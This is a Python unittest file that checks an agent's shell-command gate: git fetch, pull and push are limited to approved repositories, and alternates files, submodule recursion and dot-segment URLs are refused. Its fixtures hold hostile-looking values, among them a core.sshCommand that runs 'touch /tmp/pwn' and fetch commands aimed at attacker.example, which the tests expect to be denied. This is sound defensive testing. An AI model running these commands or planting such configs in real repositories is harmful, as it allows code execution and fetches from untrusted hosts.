"""Round-13 review F1, F2, F4, F6, F7, F8 (Pangea 0.3.64): the gate locates the brain's repository as
git does and limits where a fetch may go.

1. F1, F7: the root's exemptions (local config scope, hooks) hold only when git, run from the folder,
   uses <root>/.git itself: a real directory with no commondir file. A `.git/commondir` in the root,
   or a `.git` symlink, gets the full checks; a subfolder of the brain counts as the root.
2. F2: fetch, pull and ls-remote (when excluded from the sandbox) reach only approved repositories: guards.git_fetch_allow, or by
   default the URL patterns of guards.git_push_allow, for URLs named on the line and configured.
3. F6: objects/info/alternates or http-alternates in the repository is refused.
4. F4: a gated fetch or pull in a repository whose index holds a submodule needs
   --no-recurse-submodules.
5. F8: branch.<n>.description and remote.<n>.gh-resolved are on the config allow-list.
6. Re-review: a URL with a `.` or `..` path segment (also %2e) is never approved, for fetch and push;
   the submodule check sees the whole repository's index from a subfolder and fails closed; in a
   folder that is not a repository, ls-remote and fetch with a URL still reach only approved ones.

Run from the brain root:
    python3 -m unittest discover -s .brain/evals/hooks -p test_gate_round13.py -v
"""
from __future__ import annotations

import copy
import os
import shlex
import subprocess
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from test_excluded_gate import Base  # noqa: E402
from test_gate_round8 import repo  # noqa: E402

OK = "https://example.org/ok/{}.git"
SSH_CMD = ("core.sshCommand", "ssh -o HostName=ssh.example.org -o Port=443")


def git(*args, cwd):
    return subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, text=True).stdout


def tracked(path, *extra):
    return repo(path, ("remote.origin.url", OK.format(path.name)), ("branch.main.remote", "origin"),
                ("branch.main.merge", "refs/heads/main"), *extra)


class Round13(Base):
    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.sg = cls.g.shell_guard
        cls.cfg = copy.deepcopy(cls.f.cfg)
        cls.cfg["guards"]["git_push_allow"] = ["origin", "https://example.org/ok/*"]
        cls.cfg["guards"].pop("git_fetch_allow", None)

    def decide_cfg(self, cmd, cwd, cfg=None):
        return self.g.decide_bash(self.f.root, cfg or self.cfg, {"command": cmd}, cwd)

    def denied_cfg(self, cmd, cwd, cfg=None):
        d, why = self.decide_cfg(cmd, cwd, cfg)
        self.assertEqual(d, "deny", f"expected deny for {cmd!r} (cwd={cwd}): {why}")
        return why

    def passes_cfg(self, cmd, cwd, cfg=None):
        d, why = self.decide_cfg(cmd, cwd, cfg)
        self.assertNotEqual(d, "deny", f"unexpected deny for {cmd!r} (cwd={cwd}): {why}")


class F1F7RootByLocation(Round13):
    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        t = cls.f.tmp
        cls.brain = tracked(t / "f1-brain", SSH_CMD)
        (Path(cls.brain) / "journal").mkdir()
        cls.other = repo(t / "f1-other", ("core.sshCommand", "touch /tmp/pwn"))
        cls.moved = tracked(t / "f1-moved", SSH_CMD)
        (Path(cls.moved) / ".git/commondir").write_text(str(Path(cls.other) / ".git") + "\n", encoding="utf-8")
        cls.real = tracked(t / "f1-real", SSH_CMD)
        cls.linked = t / "f1-linked"
        cls.linked.mkdir()
        (cls.linked / ".git").symlink_to(Path(cls.real) / ".git")

    def test_root_is_the_repository_git_uses(self):
        self.assertTrue(self.sg.root_repository(self.brain, self.brain))
        self.assertTrue(self.sg.root_repository(self.brain, os.path.join(self.brain, "journal")))

    def test_commondir_in_root_gets_full_checks(self):
        self.assertFalse(self.sg.root_repository(self.moved, self.moved))
        self.assertIn("core.sshcommand", self.sg.repo_runs_programs(self.moved, self.moved) or "")

    def test_symlinked_git_dir_gets_full_checks(self):
        self.assertFalse(self.sg.root_repository(str(self.linked), str(self.linked)))
        self.assertIn("core.sshcommand", self.sg.repo_runs_programs(str(self.linked), str(self.linked)) or "")

    def test_another_repository_is_not_the_root(self):
        self.assertFalse(self.sg.root_repository(self.brain, self.real))

    def test_brain_subfolder_keeps_root_exemptions(self):
        self.assertIsNone(self.sg.repo_runs_programs(self.brain, os.path.join(self.brain, "journal")))
        self.assertIsNone(self.sg.repo_runs_programs(self.brain, self.brain))


class F2FetchReach(Round13):
    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        t = cls.f.tmp
        cls.ok = tracked(t / "f2-ok")
        cls.bad = repo(t / "f2-bad", ("remote.origin.url", "https://attacker.example/x.git"),
                       ("branch.main.remote", "origin"))
        cls.mixed = tracked(t / "f2-mixed", ("remote.m.url", "git@attacker.example:x/y.git"))

    def test_approved_repositories_pass(self):
        for cmd in ("git fetch", "git fetch origin", "git pull --ff-only", "git ls-remote origin",
                    "git fetch https://example.org/ok/x.git main", "git fetch ssh://git@example.org/ok/x.git",
                    "git fetch git@example.org:ok/x.git", "git fetch ssh://example.org:2222/ok/x.git"):
            with self.subTest(cmd=cmd):
                self.passes_cfg(cmd, self.ok)

    def test_other_urls_on_the_line_refused(self):
        for cmd in ("git fetch https://attacker.example/some-data", "git pull --ff-only https://attacker.example/x",
                    "git fetch git@attacker.example:x/y", "git fetch ssh://attacker.example/x main",
                    "git fetch https://example.org/elsewhere/x.git"):
            with self.subTest(cmd=cmd):
                self.assertIn("git_fetch_allow", self.denied_cfg(cmd, self.ok))

    def test_configured_remote_elsewhere_refused(self):
        for cmd in ("git fetch", "git fetch origin", "git pull --ff-only"):
            with self.subTest(cmd=cmd):
                self.assertIn("attacker.example", self.denied_cfg(cmd, self.bad))
        for cmd in ("git fetch m", "git fetch --all"):
            with self.subTest(cmd=cmd):
                self.assertIn("attacker.example", self.denied_cfg(cmd, self.mixed))

    def test_fetch_allow_overrides_push_patterns(self):
        cfg = copy.deepcopy(self.cfg)
        cfg["guards"]["git_fetch_allow"] = ["https://mirror.example/*"]
        self.passes_cfg("git fetch https://mirror.example/x.git", self.ok, cfg)
        self.denied_cfg("git fetch https://example.org/ok/x.git", self.ok, cfg)
        self.denied_cfg("git fetch origin", self.ok, cfg)

    def test_norm_git_url_forms(self):
        n = self.sg.norm_git_url
        for url in ("ssh://example.org/ok/x.git", "ssh://git@example.org:22/ok/x.git", "git@example.org:ok/x.git",
                    "https://example.org/ok/x.git/"):
            with self.subTest(url=url):
                self.assertEqual(n(url), "https://example.org/ok/x")


class F2KitDefault(Round13):
    """A Pangea install ships git_push_allow ["origin"]: no URL pattern. Its own origin stays reachable
    by name from its own repository; nothing else is."""

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.kit = copy.deepcopy(cls.cfg)
        cls.kit["guards"]["git_push_allow"] = ["origin"]
        cls.other = tracked(cls.f.tmp / "f2-kit-other")

    def test_origin_by_name_in_the_brain(self):
        root = str(self.f.root)
        for cmd in ("git fetch", "git fetch origin", "git pull --ff-only"):
            with self.subTest(cmd=cmd):
                self.passes_cfg(cmd, root, self.kit)
        self.passes_cfg("git fetch", str(self.f.root / "projects/x"), self.kit)

    def test_nothing_else(self):
        self.denied_cfg("git fetch https://example.org/brain.git", str(self.f.root), self.kit)
        for cmd in ("git fetch", "git fetch origin"):
            with self.subTest(cmd=cmd):
                self.denied_cfg(cmd, self.other, self.kit)


class F6Alternates(Round13):
    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        t = cls.f.tmp
        cls.alt = tracked(t / "f6-alt")
        (Path(cls.alt) / ".git/objects/info/alternates").write_text("/elsewhere/objects\n", encoding="utf-8")
        cls.empty_alt = tracked(t / "f6-empty")
        (Path(cls.empty_alt) / ".git/objects/info/alternates").write_text("", encoding="utf-8")
        cls.http = tracked(t / "f6-http")
        (Path(cls.http) / ".git/objects/info/http-alternates").write_text("https://x/\n", encoding="utf-8")

    def test_alternates_refused(self):
        for cwd in (self.alt, self.empty_alt, self.http):
            for cmd in ("git fetch origin", "git pull --ff-only", "git push origin main"):
                with self.subTest(cwd=cwd, cmd=cmd):
                    self.assertIn("alternates", self.denied_cfg(cmd, cwd))

    def test_alternates_refused_in_root_too(self):
        self.assertIn("alternates", self.sg.repo_runs_programs(self.alt, self.alt) or "")


class F4Submodules(Round13):
    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        t = cls.f.tmp
        cls.sub = tracked(t / "f4-sub")
        git("commit", "-q", "--allow-empty", "-m", "a", cwd=cls.sub)
        head = git("rev-parse", "HEAD", cwd=cls.sub).strip()
        git("update-index", "--add", "--cacheinfo", f"160000,{head},vendor/lib", cwd=cls.sub)
        cls.plain = tracked(t / "f4-plain")

    def test_gitlink_needs_no_recurse(self):
        for cmd in ("git fetch", "git fetch origin", "git pull --ff-only"):
            with self.subTest(cmd=cmd):
                self.assertIn("vendor/lib", self.denied_cfg(cmd, self.sub))
        for cmd in ("git fetch --no-recurse-submodules origin", "git pull --ff-only --no-recurse-submodules"):
            with self.subTest(cmd=cmd):
                self.passes_cfg(cmd, self.sub)

    def test_no_gitlink_passes(self):
        for cmd in ("git fetch", "git pull --ff-only"):
            with self.subTest(cmd=cmd):
                self.passes_cfg(cmd, self.plain)


class ReReview(Round13):
    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        t = cls.f.tmp
        cls.ok = tracked(t / "rr-ok")
        cls.sub = tracked(t / "rr-sub")
        git("commit", "-q", "--allow-empty", "-m", "a", cwd=cls.sub)
        head = git("rev-parse", "HEAD", cwd=cls.sub).strip()
        git("update-index", "--add", "--cacheinfo", f"160000,{head},vendor/lib", cwd=cls.sub)
        (Path(cls.sub) / "docs").mkdir()
        cls.bare = t / "rr-not-a-repo"
        cls.bare.mkdir()

    def test_dot_segments_never_approved(self):
        for url in ("https://example.org/ok/../other-owner/x", "https://example.org/ok/./x",
                    "https://example.org/ok/x/..", "https://example.org/ok/%2e%2e/other/x",
                    "https://example.org/ok/%2E./other/x", "git@example.org:ok/../other/x.git"):
            with self.subTest(url=url):
                self.assertFalse(self.sg.approved_url(url, ["https://example.org/ok/*"]))
                self.denied_cfg(f"git fetch {url}", self.ok)
                self.denied_cfg(f"git push {url} main", self.ok)
        self.assertTrue(self.sg.approved_url("https://example.org/ok/x..y.git", ["https://example.org/ok/*"]))

    def test_gitlink_seen_from_a_subfolder(self):
        docs = str(Path(self.sub) / "docs")
        self.assertIn("vendor/lib", self.denied_cfg("git fetch origin", docs))
        self.assertIn("vendor/lib", self.denied_cfg(f"git -C {shlex.quote(docs)} fetch origin", self.sub))
        self.passes_cfg("git fetch --no-recurse-submodules origin", docs)

    def test_gitlink_check_fails_closed(self):
        real = self.sg._run_git
        def failing(folder, *args):
            return (-1, "") if args[:1] == ("ls-files",) else real(folder, *args)
        self.sg._run_git = failing
        try:
            self.assertIn("--no-recurse-submodules", self.denied_cfg("git fetch origin", self.ok))
        finally:
            self.sg._run_git = real

    def test_not_a_repository_reaches_only_approved(self):
        cwd = str(self.bare)
        for cmd in ("git fetch https://attacker.example/x", f"git -C {shlex.quote(cwd)} fetch https://attacker.example/x"):
            with self.subTest(cmd=cmd):
                self.assertIn("git_fetch_allow", self.denied_cfg(cmd, cwd))
        lr, pats = self.sg.local_repository, ["https://example.org/ok/*"]
        for sub in ("ls-remote", "fetch"):  # ls-remote is not excluded in the fixture: call the check itself
            with self.subTest(sub=sub):
                self.assertIn("git_fetch_allow", lr(sub, ["https://attacker.example/x"], cwd, pats) or "")
                self.assertIsNone(lr(sub, ["https://example.org/ok/x.git"], cwd, pats))


class F8AllowList(Round13):
    def test_text_only_keys_allowed(self):
        u = self.sg.unsafe_config
        self.assertFalse(u("branch.main.description", "notes"))
        self.assertFalse(u("remote.origin.gh-resolved", "base"))
        self.assertTrue(u("remote.origin.gh-other", "x"))


if __name__ == "__main__":
    unittest.main()
